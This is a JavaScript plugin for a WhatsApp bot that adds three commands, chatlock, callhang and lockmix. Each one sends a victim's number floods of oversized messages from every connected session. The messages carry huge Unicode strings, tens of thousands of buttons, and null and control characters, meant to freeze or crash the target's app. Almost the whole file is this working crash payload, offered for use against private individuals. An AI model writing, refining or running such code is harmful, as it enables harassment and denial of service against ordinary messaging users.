// plugins/chatlock-hang.js
// Chat Lock + Call Request Hang + Target Lock style attacks
const { cmd } = require('../rizoo');
const { delay } = require('@whiskeysockets/baileys');
const chalk = require('chalk');

function getActiveSockets() {
    if (typeof global !== 'undefined' && global.activeSockets instanceof Map) return global.activeSockets;
    return new Map();
}

function getConnected() {
    const out = [];
    for (const [num, sock] of getActiveSockets().entries()) {
        if (sock && sock.user && typeof sock.relayMessage === 'function') out.push({ number: num, sock });
    }
    return out;
}

function toJid(num) {
    let n = String(num || '').replace(/[^0-9]/g, '');
    if (!n) return null;
    if (!n.endsWith('@s.whatsapp.net')) n = n + '@s.whatsapp.net';
    return n;
}

// ===========================================================
// HEAVY PERSONAL CHAT LOCK / HANG PAYLOAD
// ===========================================================
async function sendChatLockPayload(sock, targetJid) {
    // 1. viewOnce + massive unicode
    await sock.relayMessage(targetJid, {
        viewOnceMessageV2Extension: {
            message: {
                hidden: false,
                interactiveResponseMessage: {
                    body: { text: '\u200D\u0000' + 'ꦾ'.repeat(160000) },
                    header: { title: '\u0000\u200B' + '𑇂𑆵𑆴𑆿'.repeat(160000) },
                    nativeFlowMessage: {
                        buttons: Array.from({ length: 90000 }, () => ({
                            name: 'aHR0cHM6Ly9ndWFrZWdldC5naXR',
                            level: 'odWIuaW8vY3Jhc2gtZX',
                            buttonParamsJson: '\r\n' + 'ꦽ'.repeat(900)
                        })),
                        version: 4
                    }
                }
            }
        }
    }, { noSelfSync: true }).catch(() => {});

    await delay(500);

    // 2. interactive flood
    await sock.relayMessage(targetJid, {
        interactiveMessage: {
            body: { text: '‎'.repeat(40000) + 'ꦾ'.repeat(30000) },
            header: {
                title: '𑇂'.repeat(35000),
                subtitle: '\u200B'.repeat(35000)
            },
            nativeFlowMessage: {
                buttons: Array.from({ length: 60000 }, () => ({
                    name: 'cta_url',
                    buttonParamsJson: JSON.stringify({
                        display_text: '‎'.repeat(150),
                        url: 'https://wa.me/' + '9'.repeat(180)
                    })
                })),
                version: 3
            }
        }
    }, { noSelfSync: true }).catch(() => {});

    await delay(500);

    // 3. conversation unicode bomb
    const bomb = ('\u202E\u200B\u0000\uFEFFꦾ𑇂𑆵𑆴𑆿').repeat(18000);
    await sock.relayMessage(targetJid, {
        conversation: bomb
    }, { noSelfSync: true }).catch(() => {});

    await delay(400);

    // 4. album style
    await sock.relayMessage(targetJid, {
        albumMessage: {
            expectedImageCount: 70000,
            expectedVideoCount: 70000,
            contextInfo: {
                stanzaId: 'bG9jaw==',
                participant: targetJid,
                quotedMessage: { conversation: 'ꦾ'.repeat(90000) }
            }
        }
    }, { noSelfSync: true }).catch(() => {});
}

// ===========================================================
// CALL REQUEST / OFFER HANG STYLE
// ===========================================================
async function sendCallHangPayload(sock, targetJid) {
    // call offer style + heavy interactive
    await sock.relayMessage(targetJid, {
        viewOnceMessageV2Extension: {
            message: {
                hidden: false,
                interactiveResponseMessage: {
                    body: { text: '\u0000' + 'ꦾ'.repeat(140000) },
                    header: { title: '📞' + '𑇂'.repeat(100000) },
                    nativeFlowMessage: {
                        buttons: Array.from({ length: 70000 }, () => ({
                            name: 'call',
                            buttonParamsJson: '\r\n' + 'ꦽ'.repeat(1000)
                        })),
                        version: 4
                    }
                }
            }
        }
    }, { noSelfSync: true }).catch(() => {});

    await delay(600);

    // second wave
    await sock.relayMessage(targetJid, {
        interactiveMessage: {
            body: { text: '‎'.repeat(50000) },
            nativeFlowMessage: {
                buttons: Array.from({ length: 50000 }, () => ({
                    name: 'cta_call',
                    buttonParamsJson: JSON.stringify({
                        display_text: 'Incoming',
                        phone_number: '+' + '1'.repeat(20)
                    })
                })),
                version: 3
            }
        }
    }, { noSelfSync: true }).catch(() => {});
}

// ===========================================================
// COMMAND: .chatlock <number> [rounds]
// ===========================================================
cmd({
    pattern: 'chatlock',
    alias: ['lockchat', 'hangpm', 'pmhang', 'chatfreeze'],
    desc: 'Personal chat pe heavy lock/hang payload — target WhatsApp lag/freeze',
    category: 'crash',
    react: '🔒',
    use: '.chatlock <number> [rounds]',
    filename: __filename,
}, async (conn, mek, m, ctx) => {
    const { from, args, reply, isOwner } = ctx;
    if (!isOwner) return reply('⛔ Owner only');

    const num = args[0];
    const rounds = Math.max(1, Math.min(parseInt(args[1], 10) || 3, 6));
    if (!num) {
        return reply(
            `╭┈───〔 🔒 *CHAT LOCK* 〕┈───⊷\n` +
            `┋⋄ ➠ Usage: .chatlock <number> [rounds]\n` +
            `┋⋄ ➠ Example: .chatlock 923001234567 3\n` +
            `┋⋄ ➠ Rounds 1-6 (default 3)\n` +
            `╰─────────────────────⊷`
        );
    }

    const target = toJid(num);
    if (!target) return reply('❌ Invalid number');

    const sessions = getConnected();
    if (!sessions.length) return reply('❌ No active session');

    let statusMsg;
    try {
        statusMsg = await conn.sendMessage(from, {
            text: `🔒 ChatLock started → ${target}\nSessions: ${sessions.length} | Rounds: ${rounds}`
        });
    } catch (_) {}

    let ok = 0, fail = 0;
    for (let r = 0; r < rounds; r++) {
        await Promise.allSettled(sessions.map(async ({ sock, number }) => {
            try {
                await sendChatLockPayload(sock, target);
                ok++;
                console.log(chalk.green(`🔒 ${number} → chatlock round ${r + 1} OK`));
            } catch (e) {
                fail++;
            }
        }));
        await delay(1000);
    }

    const summary = `✅ ChatLock done\nTarget: ${target}\nRounds: ${rounds}\nOK: ${ok} | Fail: ${fail}`;
    try {
        await conn.sendMessage(from, { text: summary, edit: statusMsg?.key });
    } catch (_) {
        await conn.sendMessage(from, { text: summary });
    }
});

// ===========================================================
// COMMAND: .callhang <number> [rounds]
// ===========================================================
cmd({
    pattern: 'callhang',
    alias: ['hangcall', 'calllock', 'callfreeze', 'callrequest'],
    desc: 'Call-request style hang payload — target pe call/offer lag',
    category: 'crash',
    react: '📞',
    use: '.callhang <number> [rounds]',
    filename: __filename,
}, async (conn, mek, m, ctx) => {
    const { from, args, reply, isOwner } = ctx;
    if (!isOwner) return reply('⛔ Owner only');

    const num = args[0];
    const rounds = Math.max(1, Math.min(parseInt(args[1], 10) || 3, 6));
    if (!num) {
        return reply(
            `╭┈───〔 📞 *CALL HANG* 〕┈───⊷\n` +
            `┋⋄ ➠ Usage: .callhang <number> [rounds]\n` +
            `┋⋄ ➠ Example: .callhang 923001234567 4\n` +
            `╰─────────────────────⊷`
        );
    }

    const target = toJid(num);
    if (!target) return reply('❌ Invalid number');

    const sessions = getConnected();
    if (!sessions.length) return reply('❌ No active session');

    let statusMsg;
    try {
        statusMsg = await conn.sendMessage(from, {
            text: `📞 CallHang started → ${target}\nSessions: ${sessions.length} | Rounds: ${rounds}`
        });
    } catch (_) {}

    let ok = 0, fail = 0;
    for (let r = 0; r < rounds; r++) {
        await Promise.allSettled(sessions.map(async ({ sock, number }) => {
            try {
                await sendCallHangPayload(sock, target);
                ok++;
                console.log(chalk.green(`📞 ${number} → callhang round ${r + 1} OK`));
            } catch (e) {
                fail++;
            }
        }));
        await delay(1100);
    }

    const summary = `✅ CallHang done\nTarget: ${target}\nRounds: ${rounds}\nOK: ${ok} | Fail: ${fail}`;
    try {
        await conn.sendMessage(from, { text: summary, edit: statusMsg?.key });
    } catch (_) {
        await conn.sendMessage(from, { text: summary });
    }
});

// ===========================================================
// COMMAND: .lockmix <number> [rounds]  (chat + call combined)
// ===========================================================
cmd({
    pattern: 'lockmix',
    alias: ['mixhang', 'fulllock', 'pmnuke'],
    desc: 'ChatLock + CallHang dono ek saath — heavy mix',
    category: 'crash',
    react: '☢️',
    use: '.lockmix <number> [rounds]',
    filename: __filename,
}, async (conn, mek, m, ctx) => {
    const { from, args, reply, isOwner } = ctx;
    if (!isOwner) return reply('⛔ Owner only');

    const num = args[0];
    const rounds = Math.max(1, Math.min(parseInt(args[1], 10) || 2, 5));
    if (!num) {
        return reply(
            `╭┈───〔 ☢️ *LOCK MIX* 〕┈───⊷\n` +
            `┋⋄ ➠ Usage: .lockmix <number> [rounds]\n` +
            `┋⋄ ➠ Chat + Call hang combined\n` +
            `╰─────────────────────⊷`
        );
    }

    const target = toJid(num);
    if (!target) return reply('❌ Invalid number');

    const sessions = getConnected();
    if (!sessions.length) return reply('❌ No active session');

    let statusMsg;
    try {
        statusMsg = await conn.sendMessage(from, {
            text: `☢️ LockMix started → ${target}\nRounds: ${rounds}`
        });
    } catch (_) {}

    let ok = 0, fail = 0;
    for (let r = 0; r < rounds; r++) {
        await Promise.allSettled(sessions.map(async ({ sock, number }) => {
            try {
                await sendChatLockPayload(sock, target);
                await delay(400);
                await sendCallHangPayload(sock, target);
                ok++;
                console.log(chalk.green(`☢️ ${number} → lockmix round ${r + 1} OK`));
            } catch (e) {
                fail++;
            }
        }));
        await delay(1300);
    }

    const summary = `✅ LockMix done\nTarget: ${target}\nRounds: ${rounds}\nOK: ${ok} | Fail: ${fail}`;
    try {
        await conn.sendMessage(from, { text: summary, edit: statusMsg?.key });
    } catch (_) {
        await conn.sendMessage(from, { text: summary });
    }
});

console.log(chalk.gray('[chatlock-hang] loaded — chatlock | callhang | lockmix'));
